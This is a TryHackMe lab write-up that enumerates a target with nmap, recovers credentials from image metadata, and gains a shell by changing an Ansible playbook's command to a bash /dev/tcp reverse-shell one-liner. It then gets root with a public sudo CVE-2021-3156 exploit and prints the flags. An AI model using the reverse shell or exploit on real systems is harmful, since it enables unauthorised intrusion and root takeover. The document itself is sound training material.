
---
# 1. Overview

```
- Platform - Tryhackme
- Difficulty - Easy
- Operating System - Linux
- Skills Learned - Privilege Escalation
```

---

# 2. Reconnaissance

```
- Lets start the lab with nmap scan 
  
nmap -sC -sV -A -O -T4 10.48.190.58
Starting Nmap 7.95 ( https://nmap.org ) at 2026-12-13 12:38 IST
Nmap scan report for 10.48.190.58
Host is up (0.015s latency).
Not shown: 995 closed tcp ports (reset)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.7 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   2048 33:f0:03:36:26:36:8c:2f:88:95:2c:ac:c3:bc:64:65 (RSA)
|   256 4f:f3:b3:f2:6e:03:91:b2:7c:c0:53:d5:d4:03:88:46 (ECDSA)
|_  256 13:7c:47:8b:6f:f8:f4:6b:42:9a:f2:d5:3d:34:13:52 (ED25519)
80/tcp   open  http    nginx 1.4.6 (Ubuntu)
| http-git: 
|   10.48.190.58:80/.git/
|     Git repository found!
|     Repository description: Unnamed repository; edit this file 'description' to name the...
|     Remotes:
|       https://github.com/electerious/Lychee.git
|_    Project type: PHP application (guessed from .gitignore)
|_http-server-header: nginx/1.4.6 (Ubuntu)
| http-robots.txt: 7 disallowed entries 
|_/data/ /dist/ /docs/ /php/ /plugins/ /src/ /uploads/
|_http-title: Lychee
222/tcp  open  ssh     OpenSSH 9.0 (protocol 2.0)
| ssh-hostkey: 
|   256 be:cb:06:1f:33:0f:60:06:a0:5a:06:bf:06:53:33:c0 (ECDSA)
|_  256 9f:07:98:92:6e:fd:2c:2d:b0:93:fa:fe:e8:95:0c:37 (ED25519)
3000/tcp open  http    Golang net/http server
|_http-title:  Gitea: Git with a cup of tea
| fingerprint-strings: 
|   GenericLines, Help, RTSPRequest: 
|     HTTP/1.1 400 Bad Request
|     Content-Type: text/plain; charset=utf-8
|     Connection: close
|     Request
|   GetRequest: 
|     HTTP/1.0 200 OK
|     Cache-Control: no-store, no-transform
|     Content-Type: text/html; charset=UTF-8
|     Set-Cookie: i_like_gitea=706a60a12b392194; Path=/; HttpOnly; SameSite=Lax
|     Set-Cookie: _csrf=4CLLHSsUnCFPK-aFlVAJOdssPIE6MTc5NzE0NTc0MzM0MzcyMDIzMg; Path=/; Expires=Mon, 14 Dec 2026 07:09:03 GMT; HttpOnly; SameSite=Lax
|     Set-Cookie: macaron_flash=; Path=/; Max-Age=0; HttpOnly; SameSite=Lax
|     X-Frame-Options: SAMEORIGIN
|     Date: Sun, 13 Dec 2026 07:09:03 GMT
|     <!DOCTYPE html>
|     <html lang="en-US" class="theme-">
|     <head>
|     <meta charset="utf-8">
|     <meta name="viewport" content="width=device-width, initial-scale=1">
|     <title> Gitea: Git with a cup of tea</title>
|     <link rel="manifest" href="data:application/json;base64,eyJuYW1lIjoiR2l0ZWE6IEdpdCB3aXRoIGEgY3VwIG9mIHRlYSIsInNob3J0X25hbWUiOiJHaXRlYTogR2l0IHdpdGggYSBjdXAgb2YgdGVhIiwic3RhcnRfdXJsIjoiaHR0cDovL2xvY2FsaG9zdDozMDAwLyIsImljb25zIjpbeyJzcmMiOiJodHRwOi
|   HTTPOptions: 
|     HTTP/1.0 405 Method Not Allowed
|     Cache-Control: no-store, no-transform
|     Set-Cookie: i_like_gitea=116feb7d505561a7; Path=/; HttpOnly; SameSite=Lax
|     Set-Cookie: _csrf=LEfTjpaEom4HUTMnXEAv6uM3R1c6MTc5NzE0NTc0MzQzNzgyNzE0NA; Path=/; Expires=Mon, 14 Dec 2026 07:09:03 GMT; HttpOnly; SameSite=Lax
|     Set-Cookie: macaron_flash=; Path=/; Max-Age=0; HttpOnly; SameSite=Lax
|     X-Frame-Options: SAMEORIGIN
|     Date: Sun, 13 Dec 2026 07:09:03 GMT
|_    Content-Length: 0
8080/tcp open  http    SimpleHTTPServer 0.6 (Python 3.6.9)
|_http-server-header: SimpleHTTP/0.6 Python/3.6.9
|_http-title: Welcome to nginx!
1 service unrecognized despite returning data. If you know the service/version, please submit the following fingerprint at https://nmap.org/cgi-bin/submit.cgi?new-service :
SF-Port3000-TCP:V=7.95%I=7%D=12/13%Time=6B1E448F%P=x86_64-pc-linux-gnu%r(G
SF:enericLines,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20
SF:text/plain;\x20charset=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\
SF:x20Request")%r(GetRequest,1000,"HTTP/1\.0\x20200\x20OK\r\nCache-Control
SF::\x20no-store,\x20no-transform\r\nContent-Type:\x20text/html;\x20charse
SF:t=UTF-8\r\nSet-Cookie:\x20i_like_gitea=706a60a12b392194;\x20Path=/;\x20
SF:HttpOnly;\x20SameSite=Lax\r\nSet-Cookie:\x20_csrf=4CLLHSsUnCFPK-aFlVAJO
SF:dssPIE6MTc5NzE0NTc0MzM0MzcyMDIzMg;\x20Path=/;\x20Expires=Mon,\x2014\x20
SF:Dec\x202026\x2007:09:03\x20GMT;\x20HttpOnly;\x20SameSite=Lax\r\nSet-Coo
SF:kie:\x20macaron_flash=;\x20Path=/;\x20Max-Age=0;\x20HttpOnly;\x20SameSi
SF:te=Lax\r\nX-Frame-Options:\x20SAMEORIGIN\r\nDate:\x20Sun,\x2013\x20Dec\
SF:x202026\x2007:09:03\x20GMT\r\n\r\n<!DOCTYPE\x20html>\n<html\x20lang=\"e
SF:n-US\"\x20class=\"theme-\">\n<head>\n\t<meta\x20charset=\"utf-8\">\n\t<
SF:meta\x20name=\"viewport\"\x20content=\"width=device-width,\x20initial-s
SF:cale=1\">\n\t<title>\x20Gitea:\x20Git\x20with\x20a\x20cup\x20of\x20tea<
SF:/title>\n\t<link\x20rel=\"manifest\"\x20href=\"data:application/json;ba
SF:se64,eyJuYW1lIjoiR2l0ZWE6IEdpdCB3aXRoIGEgY3VwIG9mIHRlYSIsInNob3J0X25hbW
SF:UiOiJHaXRlYTogR2l0IHdpdGggYSBjdXAgb2YgdGVhIiwic3RhcnRfdXJsIjoiaHR0cDovL
SF:2xvY2FsaG9zdDozMDAwLyIsImljb25zIjpbeyJzcmMiOiJodHRwOi")%r(Help,67,"HTTP
SF:/1\.1\x20400\x20Bad\x20Request\r\nContent-Type:\x20text/plain;\x20chars
SF:et=utf-8\r\nConnection:\x20close\r\n\r\n400\x20Bad\x20Request")%r(HTTPO
SF:ptions,1C2,"HTTP/1\.0\x20405\x20Method\x20Not\x20Allowed\r\nCache-Contr
SF:ol:\x20no-store,\x20no-transform\r\nSet-Cookie:\x20i_like_gitea=116feb7
SF:d505561a7;\x20Path=/;\x20HttpOnly;\x20SameSite=Lax\r\nSet-Cookie:\x20_c
SF:srf=LEfTjpaEom4HUTMnXEAv6uM3R1c6MTc5NzE0NTc0MzQzNzgyNzE0NA;\x20Path=/;\
SF:x20Expires=Mon,\x2014\x20Dec\x202026\x2007:09:03\x20GMT;\x20HttpOnly;\x
SF:20SameSite=Lax\r\nSet-Cookie:\x20macaron_flash=;\x20Path=/;\x20Max-Age=
SF:0;\x20HttpOnly;\x20SameSite=Lax\r\nX-Frame-Options:\x20SAMEORIGIN\r\nDa
SF:te:\x20Sun,\x2013\x20Dec\x202026\x2007:09:03\x20GMT\r\nContent-Length:\
SF:x200\r\n\r\n")%r(RTSPRequest,67,"HTTP/1\.1\x20400\x20Bad\x20Request\r\n
SF:Content-Type:\x20text/plain;\x20charset=utf-8\r\nConnection:\x20close\r
SF:\n\r\n400\x20Bad\x20Request");
No exact OS matches for host (If you know what OS is running on it, see https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.95%E=4%D=12/13%OT=22%CT=1%CU=44292%PV=Y%DS=3%DC=T%G=Y%TM=6B1E44
OS:B3%P=x86_64-pc-linux-gnu)SEQ(SP=104%GCD=1%ISR=106%TI=Z%CI=Z%II=I%TS=A)SE
OS:Q(SP=105%GCD=1%ISR=10B%TI=Z%CI=Z%II=I%TS=A)SEQ(SP=106%GCD=1%ISR=105%TI=Z
OS:%CI=Z%II=I%TS=A)SEQ(SP=106%GCD=1%ISR=10C%TI=Z%CI=Z%II=I%TS=A)SEQ(SP=107%
OS:GCD=1%ISR=108%TI=Z%CI=Z%II=I%TS=A)OPS(O1=M4E8ST11NW7%O2=M4E8ST11NW7%O3=M
OS:4E8NNT11NW7%O4=M4E8ST11NW7%O5=M4E8ST11NW7%O6=M4E8ST11)WIN(W1=F4B3%W2=F4B
OS:3%W3=F4B3%W4=F4B3%W5=F4B3%W6=F4B3)ECN(R=Y%DF=Y%T=40%W=F507%O=M4E8NNSNW7%
OS:CC=Y%Q=)T1(R=Y%DF=Y%T=40%S=O%A=S+%F=AS%RD=0%Q=)T2(R=N)T3(R=N)T4(R=Y%DF=Y
OS:%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR%O=%R
OS:D=0%Q=)T6(R=Y%DF=Y%T=40%W=0%S=A%A=Z%F=R%O=%RD=0%Q=)T7(R=Y%DF=Y%T=40%W=0%
OS:S=Z%A=S+%F=AR%O=%RD=0%Q=)U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIPC
OS:K=G%RUCK=G%RUD=G)IE(R=Y%DFI=N%T=40%CD=S)

Network Distance: 3 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 8888/tcp)
HOP RTT      ADDRESS
1   16.87 ms 192.168.128.1
2   ...
3   17.02 ms 10.48.190.58

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 43.79 seconds
```

```
- The nmap helped us to find many important things like git, robots.txt etc.
```

```
- I looked through the robots.txt and tried to visiting it but got 403 forbidden most of the time.
```

![Pasted image 20261213124948](../../../../Images/Pasted%20image%2020261213124948.png)

![Pasted image 20261213125008](../../../../Images/Pasted%20image%2020261213125008.png)

```
- So after doing some manual recon i saw cat picture in which its descripton says "Strip meta data"

- Lets investigate this image
```

![Pasted image 20261213125354](../../../../Images/Pasted%20image%2020261213125354.png)

```
- I downloaded this image on my machine and used exiftool to read the meta data.

- In title part there is port 8080 and a text file lets visit it.
```

![Pasted image 20261213131652](../../../../Images/Pasted%20image%2020261213131652.png)

```
- This port showed new credentials and new port.
- So i used credentials to login and also visit a new port 
```

![Pasted image 20261213132026](../../../../Images/Pasted%20image%2020261213132026.png)

![Pasted image 20261213132449](../../../../Images/Pasted%20image%2020261213132449.png)

```
- I logged in with avaialble credentials.
```

![Pasted image 20261213132251](../../../../Images/Pasted%20image%2020261213132251.png)

```
- The new repo helped us to find our first flag - 
10d916eaea54bb5ebe36b59538146bb5

- Now lets try to get the initial access
```

![Pasted image 20261213132647](../../../../Images/Pasted%20image%2020261213132647.png)

---
# 3. Initial Access

```
- I saw that we can edit this "playbook.yaml" and also this is connected to this ansible and when i click this "run ansible playbook" it shows result of whoami command. So lets change it and try to get the reverse shell.
```

![Pasted image 20261213133143](../../../../Images/Pasted%20image%2020261213133143.png)

![Pasted image 20261213133205](../../../../Images/Pasted%20image%2020261213133205.png)

```
- After changing the command from "whoami" to "bash -c 'exec bash -i &>/dev/tcp/<your-ip>/1337 <&1'" and running ansible playbook I got the shell
```

![Pasted image 20261213133750](../../../../Images/Pasted%20image%2020261213133750.png)

![Pasted image 20261213133810](../../../../Images/Pasted%20image%2020261213133810.png)

```
- Because this shell we also got our 2nd flag.
```

![Pasted image 20261213133935](../../../../Images/Pasted%20image%2020261213133935.png)

---
# 4. Privilege Escalation

```
- After doing some manual investigation i didnt found any thing special so i used linpeas.
- Linpeas helped me to find vulnerable sudo version lets use it for root shell
```

![Pasted image 20261213200200](../../../../Images/Pasted%20image%2020261213200200.png)

```
- Linpeas also gave us a link for this cve so lets have a look into it - https://codeload.github.com/blasty/CVE-2021-3156/zip/main
  
- tar -cvf: It is used to create a new archive. -c creates a new archive, -v means verbose mode and -f indicates the filename of the archive i.e. exploit.tar in the above command.
```

![Pasted image 20261213204339](../../../../Images/Pasted%20image%2020261213204339.png)

![Pasted image 20261213204633](../../../../Images/Pasted%20image%2020261213204633.png)

```
- Here, tar xopf extract files from the archive(-x) preserving its ownership(-o), permissions(-p) and filename(-f).
  
- This gave me ".sudo-hax-me-a-sandwich" so i ran it on victim machine 
```

![Pasted image 20261213205326](../../../../Images/Pasted%20image%2020261213205326.png)

```
- I ran this exploit and root shell and flag too.
- Hence solved, Its Simply Lovely.
```

![Pasted image 20261213210140](../../../../Images/Pasted%20image%2020261213210140.png)